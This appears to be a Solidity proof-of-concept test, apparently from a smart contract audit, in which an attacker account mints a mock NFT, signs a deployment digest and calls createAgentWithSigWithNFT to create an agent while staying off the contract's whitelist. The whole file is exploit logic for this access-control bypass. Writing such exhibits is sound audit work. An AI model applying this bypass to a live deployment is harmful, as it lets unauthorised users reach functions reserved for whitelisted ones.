// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        uint256 pk = 0xA11CE;
        address attacker = vm.addr(pk);
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker already whitelisted");

        MockERC721 nft = new MockERC721();
        uint256 tokenId = 4242;
        nft.mint(attacker, tokenId);
        blueprint.setNFTContractAddress(address(nft));

        bytes32 pid = keccak256("exploit-project-sig-nft");
        string memory proposal = "base64Proposal";
        string memory serverURL = "https://app.crestal.network";
        address privateWorker = address(0);

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithSigWithNFT(bytes32,string,address,string,bytes,uint256)",
            pid,
            proposal,
            privateWorker,
            serverURL,
            sig,
            tokenId
        );

        bool ok = _bypass("nonWhitelistedCreatesAgentWithSigNFT", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "agent not created for non-whitelisted attacker"
        );
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");
    }
}
